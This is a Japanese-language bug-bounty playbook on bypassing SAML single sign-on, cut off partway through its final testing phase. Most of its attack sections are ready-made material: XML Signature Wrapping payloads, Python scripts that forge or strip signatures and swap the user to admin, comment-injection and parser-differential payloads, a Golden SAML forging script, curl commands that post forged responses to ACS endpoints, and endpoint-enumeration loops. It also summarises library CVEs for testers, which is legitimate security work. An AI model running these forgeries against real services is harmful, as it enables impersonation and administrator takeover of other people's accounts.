# SAML 認証バイパス攻撃パターン

> 2024-2025年に ruby-saml, samlify, php-saml 等で重大な脆弱性が連続発見された注目カテゴリ。
> 認証バイパスは Critical 評価のため、Bug Bounty Range: $5,000 - $50,000+

---

## 1. SAML の基本フロー

```
SP-Initiated SSO フロー:

1. ユーザー → SP (Service Provider)
   GET https://app.example.com/dashboard
   → 未認証のため IdP へリダイレクト

2. SP → IdP (Identity Provider) へリダイレクト
   GET https://idp.example.com/saml/sso?SAMLRequest=<Base64エンコードされたAuthnRequest>

3. ユーザー → IdP で認証 (ID/パスワード入力)

4. IdP → SP へ SAMLResponse を POST (ブラウザ経由)
   POST https://app.example.com/saml/acs
   Content-Type: application/x-www-form-urlencoded
   SAMLResponse=<Base64エンコードされた署名付きXML>&RelayState=<元URL>

5. SP が SAMLResponse を検証 → セッション発行 → ダッシュボードへリダイレクト
```

```
SAMLResponse の構造:

<samlp:Response>
  <saml:Issuer>https://idp.example.com</saml:Issuer>
  <ds:Signature>
    <!-- Response 全体の署名 -->
  </ds:Signature>
  <saml:Assertion>
    <saml:Issuer>https://idp.example.com</saml:Issuer>
    <ds:Signature>
      <!-- Assertion 単体の署名 -->
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
      <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
        <saml:SubjectConfirmationData
          Recipient="https://app.example.com/saml/acs"
          NotOnOrAfter="2025-01-01T00:05:00Z" />
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore="..." NotOnOrAfter="...">
      <saml:AudienceRestriction>
        <saml:Audience>https://app.example.com</saml:Audience>
      </saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AttributeStatement>
      <saml:Attribute Name="role">
        <saml:AttributeValue>admin</saml:AttributeValue>
      </saml:Attribute>
      <saml:Attribute Name="email">
        <saml:AttributeValue>user@example.com</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
```

**攻撃のポイント:** SP が SAMLResponse を受信してから認証完了するまでの検証処理に脆弱性が存在する場合、攻撃者は任意のユーザーとして認証バイパスが可能。

---

## 2. XML Signature Wrapping (XSW)

### 概要

署名済みの正規 Assertion を XML 構造内に残しつつ、別の場所に攻撃者が作成した未署名 Assertion を挿入する。SP が署名検証時に参照するノードと、実際に認証情報を抽出するノードが異なることを悪用する。

### XSW1: 署名済み Response の後に悪意の Response を追加

```xml
<!-- 署名検証: 最初の Response (署名済み) を検証 → OK -->
<!-- 値抽出: 最後の Response 内の Assertion を使用 → admin -->
<samlp:Response ID="_response_original">
  <ds:Signature>
    <ds:SignedInfo>
      <ds:Reference URI="#_response_original" />
    </ds:SignedInfo>
  </ds:Signature>
  <saml:Assertion ID="_assertion_original">
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
<!-- ↓ 攻撃者が追加 -->
<samlp:Response>
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### XSW2: 悪意の Assertion を署名済み Assertion の前に挿入

```xml
<samlp:Response>
  <ds:Signature>
    <ds:Reference URI="#_assertion_original" />
  </ds:Signature>
  <!-- ↓ 攻撃者が挿入 (先頭に配置) -->
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <!-- ↓ 署名済みオリジナル (署名検証はこちらを参照) -->
  <saml:Assertion ID="_assertion_original">
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### XSW3: 悪意の Assertion を署名済み Assertion の後に挿入

```xml
<samlp:Response>
  <saml:Assertion ID="_assertion_original">
    <ds:Signature>
      <ds:Reference URI="#_assertion_original" />
    </ds:Signature>
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <!-- ↓ 攻撃者が追加 -->
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### XSW4: 署名内の Object 要素に正規 Assertion を移動

```xml
<samlp:Response>
  <!-- ↓ 攻撃者の Assertion (SPが値を抽出) -->
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <ds:Signature>
    <ds:SignedInfo>
      <ds:Reference URI="#_assertion_original" />
    </ds:SignedInfo>
    <ds:Object>
      <!-- ↓ 正規 Assertion を Signature の Object 内に移動 (署名検証で参照) -->
      <saml:Assertion ID="_assertion_original">
        <saml:Subject>
          <saml:NameID>user@example.com</saml:NameID>
        </saml:Subject>
      </saml:Assertion>
    </ds:Object>
  </ds:Signature>
</samlp:Response>
```

### XSW5: 署名済み Assertion の Subject を変更し、正規 Assertion を Signature 内に格納

```xml
<samlp:Response>
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
    <ds:Signature>
      <ds:SignedInfo>
        <ds:Reference URI="#_assertion_original" />
      </ds:SignedInfo>
      <ds:Object>
        <saml:Assertion ID="_assertion_original">
          <saml:Subject>
            <saml:NameID>user@example.com</saml:NameID>
          </saml:Subject>
        </saml:Assertion>
      </ds:Object>
    </ds:Signature>
  </saml:Assertion>
</samlp:Response>
```

### XSW6: 正規 Assertion のコピーを Extensions 内に格納

```xml
<samlp:Response>
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <samlp:Extensions>
    <!-- 署名検証対象の正規 Assertion -->
    <saml:Assertion ID="_assertion_original">
      <ds:Signature>
        <ds:Reference URI="#_assertion_original" />
      </ds:Signature>
      <saml:Subject>
        <saml:NameID>user@example.com</saml:NameID>
      </saml:Subject>
    </saml:Assertion>
  </samlp:Extensions>
</samlp:Response>
```

### XSW7: 正規 Assertion のコピーを悪意の Assertion の子要素に格納

```xml
<samlp:Response>
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
    <saml:Advice>
      <!-- 正規 Assertion を Advice 内に格納 -->
      <saml:Assertion ID="_assertion_original">
        <ds:Signature>
          <ds:Reference URI="#_assertion_original" />
        </ds:Signature>
        <saml:Subject>
          <saml:NameID>user@example.com</saml:NameID>
        </saml:Subject>
      </saml:Assertion>
    </saml:Advice>
  </saml:Assertion>
</samlp:Response>
```

### XSW8: 正規 Assertion を Response の Signature の Object 内に移動 (Response レベル署名)

```xml
<samlp:Response ID="_response_original">
  <saml:Assertion ID="_evil">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <ds:Signature>
    <ds:SignedInfo>
      <ds:Reference URI="#_response_original" />
    </ds:SignedInfo>
    <ds:KeyInfo />
    <ds:Object>
      <!-- 正規の Response 全体をここに移動 -->
      <samlp:Response ID="_response_original_copy">
        <saml:Assertion ID="_assertion_original">
          <saml:Subject>
            <saml:NameID>user@example.com</saml:NameID>
          </saml:Subject>
        </saml:Assertion>
      </samlp:Response>
    </ds:Object>
  </ds:Signature>
</samlp:Response>
```

### XSW テスト手順

```bash
# Step 1: 正規の SAMLResponse を Burp Suite で傍受
# POST https://app.example.com/saml/acs
# SAMLResponse=PHN...(Base64)

# Step 2: Base64 デコード
echo "$SAML_RESPONSE_BASE64" | base64 -d > saml_response.xml

# Step 3: XML を整形して確認
xmllint --format saml_response.xml

# Step 4: XSW 各パターンの XML を手動で作成
# 署名済み Assertion の ID を確認し、悪意の Assertion を挿入

# Step 5: 改竄済み XML を Base64 エンコード
cat modified_saml.xml | base64 -w0 > modified_saml_b64.txt

# Step 6: 送信
curl -X POST "https://app.example.com/saml/acs" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "SAMLResponse=$(cat modified_saml_b64.txt)&RelayState=$(cat relay_state.txt)"
```

```python
#!/usr/bin/env python3
"""XSW 自動テストスクリプト"""
import base64
import copy
import sys
from lxml import etree

SAML_NS = "urn:oasis:names:tc:SAML:2.0:assertion"
SAMLP_NS = "urn:oasis:names:tc:SAML:2.0:protocol"
DS_NS = "http://www.w3.org/2000/09/xmldsig#"

NS = {
    "saml": SAML_NS,
    "samlp": SAMLP_NS,
    "ds": DS_NS,
}

def load_saml_response(b64_response):
    xml_bytes = base64.b64decode(b64_response)
    return etree.fromstring(xml_bytes)

def create_evil_assertion(original_assertion, target_email):
    evil = copy.deepcopy(original_assertion)
    # 署名を除去
    for sig in evil.findall(".//ds:Signature", NS):
        sig.getparent().remove(sig)
    # NameID を変更
    nameid = evil.find(".//saml:NameID", NS)
    if nameid is not None:
        nameid.text = target_email
    # ID を変更
    evil.set("ID", "_evil_assertion")
    return evil

def xsw2_attack(root, target_email):
    """XSW2: 悪意の Assertion を署名済み Assertion の前に挿入"""
    modified = copy.deepcopy(root)
    original_assertion = modified.find(".//saml:Assertion", NS)
    evil = create_evil_assertion(original_assertion, target_email)
    # 署名済み Assertion の前に挿入
    parent = original_assertion.getparent()
    idx = list(parent).index(original_assertion)
    parent.insert(idx, evil)
    return modified

def xsw3_attack(root, target_email):
    """XSW3: 悪意の Assertion を署名済み Assertion の後に挿入"""
    modified = copy.deepcopy(root)
    original_assertion = modified.find(".//saml:Assertion", NS)
    evil = create_evil_assertion(original_assertion, target_email)
    original_assertion.getparent().append(evil)
    return modified

def encode_saml(root):
    xml_str = etree.tostring(root, xml_declaration=True, encoding="UTF-8")
    return base64.b64encode(xml_str).decode()

if __name__ == "__main__":
    b64_response = sys.argv[1]
    target = sys.argv[2] if len(sys.argv) > 2 else "admin@example.com"

    root = load_saml_response(b64_response)
    print("[*] Original SAMLResponse loaded")

    for name, func in [("XSW2", xsw2_attack), ("XSW3", xsw3_attack)]:
        modified = func(root, target)
        b64 = encode_saml(modified)
        print(f"\n[{name}] Modified SAMLResponse (Base64):")
        print(b64[:100] + "...")
```

---

## 3. Parser Differential (パーサー差異攻撃)

### 概要

SAML ライブラリが XML の署名検証と値抽出で異なるパーサー（または同一パーサーの異なる API）を使用する場合、両者が異なるノードを参照することで署名バイパスが可能になる。

### パターン A: ruby-saml CVE-2025-25291 / CVE-2025-25292

**影響:** ruby-saml < 1.12.4 / < 1.18.0
**CVSS:** 9.8 (Critical)
**発見者:** ahacker1 (GitHub Security Lab)

```
原因: ruby-saml は署名検証に REXML、値抽出に Nokogiri (libxml2) を使用。
両パーサーの XML 処理に差異があり、異なるノードを参照させることが可能。

攻撃フロー:
1. 正規のユーザーとして IdP で認証し、署名済み SAMLResponse を取得
2. XML を細工して、REXML が検証する部分と Nokogiri が値を抽出する部分を分離
3. Nokogiri が参照する部分に admin のメールアドレスを配置
4. 細工済み SAMLResponse を SP に送信 → admin として認証
```

```xml
<!-- ruby-saml パーサー差異を悪用した攻撃 XML の概念例 -->
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
                  ID="_original">
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
      <ds:SignedInfo>
        <ds:Reference URI="#_original">
          <!-- DigestValue は正規 Assertion のもの -->
        </ds:Reference>
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <!-- REXML はこのノードを参照 (署名検証対象) -->
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
  <!-- Nokogiri の XPath 評価では以下が優先される場合がある -->
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### パターン B: XML コメントインジェクション

```xml
<!-- パターン 1: NameID 内のコメント -->
<saml:NameID>user@evil.com<!-- -->.target.com</saml:NameID>

<!-- パーサーA (コメント除去後に処理): user@evil.com.target.com -->
<!-- パーサーB (コメント前で切り詰め):  user@evil.com -->

<!-- パターン 2: NameID 中間にコメント挿入 -->
<saml:NameID>admin<!-- -->@example.com</saml:NameID>

<!-- パーサーA: admin@example.com (コメント除去 → 結合) -->
<!-- パーサーB: admin (コメント前のテキストノードのみ取得) -->

<!-- パターン 3: メールアドレスの改竄 -->
<saml:NameID>user@target.com<!-- -->.evil.com</saml:NameID>

<!-- 署名検証は全テキスト (user@target.com.evil.com) で通過 -->
<!-- アプリケーションはコメント前のみ使用 → user@target.com -->
```

```bash
# コメントインジェクションのテスト手順
# 1. 正規の SAMLResponse を取得
echo "$SAML_B64" | base64 -d > original.xml

# 2. NameID にコメントを挿入
# user@example.com → admin<!-- -->@example.com
sed -i 's|<saml:NameID>user@example.com</saml:NameID>|<saml:NameID>admin<!-- -->@example.com</saml:NameID>|' modified.xml

# 3. 再エンコードして送信
MODIFIED_B64=$(cat modified.xml | base64 -w0)
curl -X POST "https://app.example.com/saml/acs" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "SAMLResponse=$MODIFIED_B64"
```

### パターン C: libxml2 Canonicalization バグの悪用

```
libxml2 の C14N (Canonical XML) 処理では、特定のケースで
テキストノードとコメントの扱いが仕様と異なる。

例: Exclusive C14N vs Inclusive C14N の差異
- Exclusive C14N: 名前空間の伝播を制限
- Inclusive C14N: 祖先要素の名前空間を全て含む

攻撃:
1. 名前空間を巧妙に再定義して、C14N 処理後のダイジェストに影響を与える
2. 署名検証は通過するが、アプリケーションが参照する値が異なる
```

```xml
<!-- 名前空間の再定義を利用した攻撃 -->
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
                xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
  <saml:Assertion ID="_orig">
    <ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
      <ds:SignedInfo>
        <ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#" />
        <ds:Reference URI="#_orig" />
      </ds:SignedInfo>
    </ds:Signature>
    <saml:Subject>
      <!-- 名前空間を局所的に再定義 -->
      <saml:NameID xmlns:saml="http://evil.com/ns">admin@evil.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### パターン D: CDATA セクションの差異

```xml
<!-- CDATA を使った NameID 値の操作 -->
<saml:NameID>user<![CDATA[@evil.com]]>@target.com</saml:NameID>

<!-- パーサーA: テキストを結合 → user@evil.com@target.com -->
<!-- パーサーB: 最初のテキストノードのみ → user -->
<!-- パーサーC: CDATA 後のテキストのみ → @target.com -->
```

---

## 4. 署名なし Assertion

### パターン A: Response の署名削除

```xml
<!-- 元の Response (Response レベルの署名あり) -->
<samlp:Response>
  <ds:Signature>...</ds:Signature>
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>

<!-- 攻撃: Signature 要素を削除 + NameID を変更 -->
<samlp:Response>
  <!-- Signature 要素なし -->
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### パターン B: Assertion の署名削除

```xml
<!-- 元の Response (Assertion レベルの署名あり) -->
<samlp:Response>
  <saml:Assertion>
    <ds:Signature>...</ds:Signature>
    <saml:Subject>
      <saml:NameID>user@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>

<!-- 攻撃: Assertion 内の Signature を削除 + NameID 変更 -->
<samlp:Response>
  <saml:Assertion>
    <!-- Signature なし -->
    <saml:Subject>
      <saml:NameID>admin@example.com</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### パターン C: 署名の必須チェック不備

```bash
# テスト手順: 署名要素を段階的に削除

# Step 1: Response と Assertion 両方の Signature を削除
python3 -c "
from lxml import etree
import base64, sys

b64 = sys.argv[1]
xml = base64.b64decode(b64)
root = etree.fromstring(xml)

# 全 Signature 要素を削除
ns = {'ds': 'http://www.w3.org/2000/09/xmldsig#'}
for sig in root.findall('.//ds:Signature', ns):
    sig.getparent().remove(sig)

# NameID を admin に変更
ns_saml = {'saml': 'urn:oasis:names:tc:SAML:2.0:assertion'}
for nameid in root.findall('.//saml:NameID', ns_saml):
    nameid.text = 'admin@example.com'

print(base64.b64encode(etree.tostring(root)).decode())
" "$SAML_RESPONSE_B64"

# Step 2: Response の Signature のみ削除 (Assertion の Signature は残す)
# Step 3: Assertion の Signature のみ削除 (Response の Signature は残す)
# 各パターンで ACS に送信し、ログイン結果を確認
```

### パターン D: SignatureValue / DigestValue の空値

```xml
<!-- 署名値を空にする -->
<ds:Signature>
  <ds:SignedInfo>
    <ds:Reference URI="#_assertion">
      <ds:DigestValue></ds:DigestValue>  <!-- 空 -->
    </ds:Reference>
  </ds:SignedInfo>
  <ds:SignatureValue></ds:SignatureValue>  <!-- 空 -->
</ds:Signature>
```

---

## 5. Golden SAML Response

### 概要

IdP の署名用秘密鍵を入手できた場合、任意のユーザーとして任意の SP に対して有効な SAMLResponse を自由に構築できる。実際には AD FS サーバーや Azure AD Connect のデータベースから署名鍵をエクスポートする攻撃 (SolarWinds 事件で実際に使用された)。

バグバウンティにおいては、IdP のメタデータから公開鍵を取得し、SP 側の鍵検証不備を突くケースが該当する。

### メタデータからの公開鍵取得

```bash
# IdP のメタデータ取得
curl -s "https://idp.example.com/saml/metadata" | xmllint --format -

# メタデータ XML 内の X509Certificate を抽出
curl -s "https://idp.example.com/saml/metadata" | \
  xmllint --xpath "//ds:X509Certificate/text()" \
  --namespace ds="http://www.w3.org/2000/09/xmldsig#" - 2>/dev/null

# SP のメタデータから ACS URL と EntityID を取得
curl -s "https://app.example.com/saml/metadata" | xmllint --format -
```

### 署名鍵を利用した Assertion 偽造

```python
#!/usr/bin/env python3
"""Golden SAML Response 生成 (秘密鍵が入手済みの場合)"""
from lxml import etree
from signxml import XMLSigner
from datetime import datetime, timedelta
import base64

SAML_NS = "urn:oasis:names:tc:SAML:2.0:assertion"
SAMLP_NS = "urn:oasis:names:tc:SAML:2.0:protocol"

def create_golden_saml(
    idp_private_key_path: str,
    idp_cert_path: str,
    sp_acs_url: str,
    sp_entity_id: str,
    target_email: str,
    target_role: str = "admin",
):
    now = datetime.utcnow()
    not_after = now + timedelta(minutes=5)

    response_xml = f"""
    <samlp:Response xmlns:samlp="{SAMLP_NS}"
                    xmlns:saml="{SAML_NS}"
                    ID="_golden_response"
                    Version="2.0"
                    IssueInstant="{now.isoformat()}Z"
                    Destination="{sp_acs_url}">
      <saml:Issuer>https://idp.example.com</saml:Issuer>
      <samlp:Status>
        <samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success" />
      </samlp:Status>
      <saml:Assertion ID="_golden_assertion" Version="2.0"
                      IssueInstant="{now.isoformat()}Z">
        <saml:Issuer>https://idp.example.com</saml:Issuer>
        <saml:Subject>
          <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">
            {target_email}
          </saml:NameID>
          <saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">
            <saml:SubjectConfirmationData
              Recipient="{sp_acs_url}"
              NotOnOrAfter="{not_after.isoformat()}Z" />
          </saml:SubjectConfirmation>
        </saml:Subject>
        <saml:Conditions NotBefore="{now.isoformat()}Z"
                         NotOnOrAfter="{not_after.isoformat()}Z">
          <saml:AudienceRestriction>
            <saml:Audience>{sp_entity_id}</saml:Audience>
          </saml:AudienceRestriction>
        </saml:Conditions>
        <saml:AttributeStatement>
          <saml:Attribute Name="role">
            <saml:AttributeValue>{target_role}</saml:AttributeValue>
          </saml:Attribute>
        </saml:AttributeStatement>
      </saml:Assertion>
    </samlp:Response>
    """

    root = etree.fromstring(response_xml.encode())

    # 秘密鍵で署名
    with open(idp_private_key_path, "rb") as f:
        private_key = f.read()
    with open(idp_cert_path, "rb") as f:
        cert = f.read()

    signer = XMLSigner(
        method=signxml.methods.enveloped,
        signature_algorithm="rsa-sha256",
        digest_algorithm="sha256",
    )
    assertion = root.find(f".//{{{SAML_NS}}}Assertion")
    signed_assertion = signer.sign(assertion, key=private_key, cert=cert)

    # 署名済み Assertion を Response に再挿入
    root.remove(root.find(f".//{{{SAML_NS}}}Assertion"))
    root.append(signed_assertion)

    return base64.b64encode(etree.tostring(root)).decode()
```

### バグバウンティでの応用: SP の鍵検証不備

```bash
# SP が IdP の公開鍵を検証しないケース

# 1. 攻撃者が自前の鍵ペアを生成
openssl req -x509 -newkey rsa:2048 -keyout attacker_key.pem \
  -out attacker_cert.pem -days 365 -nodes \
  -subj "/CN=Evil IdP"

# 2. 攻撃者の鍵で署名した SAMLResponse を作成
# (上記 Python スクリプトで attacker_key.pem を使用)

# 3. SP の ACS に送信
# SP が IdP のメタデータの証明書と照合しない場合 → 認証バイパス

# テスト: SP が任意の証明書を受け入れるか確認
curl -X POST "https://app.example.com/saml/acs" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "SAMLResponse=$ATTACKER_SIGNED_B64"
```

---

## 6. SAML ライブラリ別の既知脆弱性

### ruby-saml

```
CVE-2025-25291 / CVE-2025-25292 (Critical, CVSS 9.8)
  影響: ruby-saml < 1.12.4, < 1.18.0
  攻撃: REXML と Nokogiri のパーサー差異を悪用した認証バイパス
  条件: 有効なユーザーの署名済み SAMLResponse が1つあればよい
  修正: 1.12.4 / 1.18.0 で REXML のみに統一

CVE-2024-45409 (Critical, CVSS 10.0)
  影響: ruby-saml < 1.12.3, < 1.17.0
  攻撃: Signature Wrapping による認証バイパス
  条件: 署名済み SAML document が手元にあれば任意ユーザーとしてログイン
  原因: XPath クエリが署名済み要素以外の Assertion も参照してしまう
```

```bash
# ruby-saml バージョン確認
# Gemfile.lock から確認
grep "ruby-saml" Gemfile.lock
# ruby-saml (1.11.0) → 脆弱
# ruby-saml (1.18.0) → 安全

# ruby-saml を使用するアプリケーションの推測
# - Ruby on Rails + omniauth-saml
# - GitLab CE/EE (CVE-2024-45409 で直接影響を受けた)
# - Discourse
```

### samlify (Node.js)

```
CVE-2025-47949 (Critical, CVSS 9.8)
  影響: samlify <= 2.9.1
  攻撃: Signature Wrapping による認証バイパス
  条件: 署名済み SAMLResponse があれば任意ユーザーとして認証
  原因: 署名検証後に DOM から Assertion を取得する際に
        署名対象外のノードを参照してしまう

# samlify を使用するアプリケーションの推測
# - Node.js + Express ベースの SAML SP
# - package.json に "samlify" が含まれる
```

```bash
# samlify バージョン確認
grep "samlify" package-lock.json
# "samlify": { "version": "2.8.0" } → 脆弱
```

### python3-saml (OneLogin)

```
CVE-2024-45405 (High, CVSS 8.1)
  影響: python3-saml < 1.16.0, python-saml < 2.14.0 (fork含む)
  攻撃: RejectingParser の不備により DTD/Entity が処理される
  条件: XML Entity Expansion (XXE) が可能

一般的な脆弱性パターン:
  - Signature 検証の不備 (wantAssertionsSigned 設定が False)
  - 証明書の Pinning なし (任意の証明書を受け入れる)
```

### php-saml (OneLogin)

```
CVE-2024-22340 (High)
  影響: php-saml < 4.2.0
  攻撃: XML Signature Wrapping
  条件: 署名済み SAMLResponse の入手

# php-saml を使用するアプリケーションの推測
# - Laravel + socialiteproviders/saml2
# - SimpleSAMLphp
# - Nextcloud (SAML連携)
```

### Spring Security SAML

```
CVE-2022-22978 (Critical, CVSS 9.8)
  影響: Spring Security 5.5.x < 5.5.7, 5.6.x < 5.6.4
  攻撃: RelyingPartyRegistration の署名検証バイパス
  条件: RegexRequestMatcher のパス正規化差異

一般的な脆弱性パターン:
  - OpenSAML のデフォルト設定では Assertion の署名が必須でない場合がある
  - SAML メタデータの自動リロードで悪意の IdP メタデータに差し替え
```

---

## 7. 検出ロジック

### SAML SSO エンドポイントの発見

```bash
# 一般的な SAML エンドポイントを探索
COMMON_SAML_PATHS=(
  "/saml/acs"
  "/saml/sso"
  "/saml/login"
  "/saml/consume"
  "/saml/callback"
  "/saml2/acs"
  "/saml2/sso"
  "/auth/saml/callback"
  "/sso/saml"
  "/api/auth/saml"
  "/users/auth/saml/callback"    # Devise + OmniAuth
  "/auth/realms/master/protocol/saml"  # Keycloak
  "/simplesaml/module.php/saml/sp/saml2-acs.php"  # SimpleSAMLphp
  "/adfs/ls"                     # AD FS
  "/saml/SSO"
  "/saml/metadata"
  "/saml/sp/metadata"
  "/.well-known/saml-configuration"
)

for PATH in "${COMMON_SAML_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com$PATH")
  if [[ "$STATUS" != "404" && "$STATUS" != "000" ]]; then
    echo "[FOUND] $PATH → HTTP $STATUS"
  fi
done

# メタデータから IdP / SP 情報を取得
curl -s "https://target.com/saml/metadata" | xmllint --format - 2>/dev/null
curl -s "https://target.com/saml/sp/metadata" | xmllint --format - 2>/dev/null
```

### 使用ライブラリの推測

```bash
# レスポンスヘッダーからフレームワークを推測
curl -s -D - "https://target.com/saml/acs" | grep -iE "server|x-powered-by|set-cookie"

# Cookie 名からフレームワークを推測
# _session_id / _rails_session → Ruby on Rails → ruby-saml の可能性
# PHPSESSID → PHP → php-saml / SimpleSAMLphp の可能性
# JSESSIONID → Java → Spring Security SAML / OpenSAML の可能性
# connect.sid → Node.js → samlify / passport-saml の可能性

# エラーメッセージからの推測
curl -X POST "https://target.com/saml/acs" \
  -d "SAMLResponse=INVALID_BASE64" \
  2>&1 | head -20
# エラーメッセージにライブラリ名/スタックトレースが含まれる場合がある

# GitHub / package registry の確認 (OSS ターゲットの場合)
# Gemfile: gem 'ruby-saml' / gem 'omniauth-saml'
# package.json: "samlify" / "passport-saml" / "@node-saml/passport-saml"
# requirements.txt: python3-saml / pysaml2
# pom.xml: spring-security-saml2-service-provider
# composer.json: onelogin/php-saml
```

### SAML ログインフローの傍受

```bash
# Burp Suite でのテスト手順

# 1. ブラウザで SAML SSO ログインを実行 (Burp Proxy 経由)
# 2. HTTP History で以下をフィルタリング:
#    - SAMLRequest を含むリクエスト (SP → IdP)
#    - SAMLResponse を含むリクエスト (IdP → SP)
# 3. SAMLResponse をデコード
echo "$SAML_RESPONSE" | python3 -c "
import sys, base64, urllib.parse, zlib
raw = sys.stdin.read().strip()
# URL デコード
decoded = urllib.parse.unquote(raw)
# Base64 デコード
xml = base64.b64decode(decoded)
# deflate の場合 (SAMLRequest でよく使われる)
try:
    xml = zlib.decompress(xml, -15)
except:
    pass
print(xml.decode('utf-8'))
"
```

---

## 8. テスト手順テンプレート

### Phase 1: 偵察

```
[ ] SAML エンドポイントの発見 (ACS URL, SSO URL, Metadata URL)
[ ] SP / IdP のメタデータを取得
[ ] 使用ライブラリ・フレームワークの推測
[ ] IdP の公開鍵 (X509Certificate) の取得
```

### Phase 2: SAMLResponse の取得と分析

```bash
# 1. 正規のログインフローで SAMLResponse を傍受
# Burp Suite → Proxy → HTTP History → SAMLResponse を検索

# 2. Base64 デコード
echo "$SAML_RESPONSE_B64" | base64 -d > saml_response.xml
xmllint --format saml_response.xml

# 3. 構造分析
# - Response レベルの Signature があるか
# - Assertion レベルの Signature があるか
# - NameID の値
# - Assertion の ID 属性
# - Reference URI がどの要素を指しているか
# - SubjectConfirmationData の Recipient と NotOnOrAfter
# - Conditions の AudienceRestriction

# 4. NameID フォーマットの確認
# emailAddress → メールアドレスで認証
# unspecified → 任意の識別子
# persistent → 永続 ID (UUID 等)
```

### Phase 3: 署名削除テスト

```bash
# Signature 要素を全て削除 + NameID 変更
python3 -c "
from lxml import etree
import base64, sys

b64 = sys.argv[1]
xml = base64.b64decode(b64)
root = etree.fromstring(xml)

# Signature を削除
for sig in root.iter('{http://www.w3.org/2000/09/xmldsig#}Signature'):
    sig.getparent().remove(sig)

# NameID を変更
for nameid in root.iter('{urn:oasis:names:tc:SAML:2.0:assertion}NameID'):
    nameid.text = 'admin@example.com'

result = base64.b64encode(etree.tostring(root)).decode()
print(result)
" "$SAML_RESPONSE_B64" > unsigned_b64.txt

curl -X POST "https://app.example.com/saml/acs" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "SAMLResponse=$(cat unsigned_b64.txt)"
```

### Phase 4: XSW テスト (8パターン)

```
[ ] XSW1: Response の後に別 Response を追加
[ ] XSW2: 悪意の Assertion を署名済み Assertion の前に挿入
[ ] XSW3: 悪意の Assertion を署名済み Assertion の後に挿入
[ ] XSW4: 正規 Assertion を Signature の Object 内に移動
[ ] XSW5: 正規 Assertion を悪意の Assertion 内の Signature の Object に格納
[ ] XSW6: 正規 Assertion を Extensions 内に移動
[ ] XSW7: 正規 Assertion を悪意の Assertion の Advice 内に格納
[ ] XSW8: 正規 Response を Signature の Object 内に移動
```

### Phase 5: コメントインジェクションテスト

```
[ ] NameID 内にコメント挿入: admin<!-- -->@example.com
[ ] NameID のドメイン部分にコメント: user@evil.com<!-- -->.target.com
[ ] Attribute 値内にコメント挿入
[ ] CDATA セクションの挿入テスト
```

### Phase 6: パーサー差異テスト

```
[ ] 名前空間の再定義
[ ] 重複する Assertion 要素の挿入
[ ] 異なるエンコーディング宣言
[ ] DTD 宣言の挿入 (XXE テスト)
[ ] 不正な XML 構造 (パーサーのエラーハンドリング差異)
```

### Phase 7: 自前鍵でのテスト

```bash
# 自前の鍵ペアで署名した SAMLResponse を送信
# SP が IdP の公開鍵を Pinning しているかの確認

openssl req -x509 -newkey rsa:2048 -keyout test_key.pem \
  -out test_cert.pem -days 1 -nodes \
  -subj "/CN=Test"

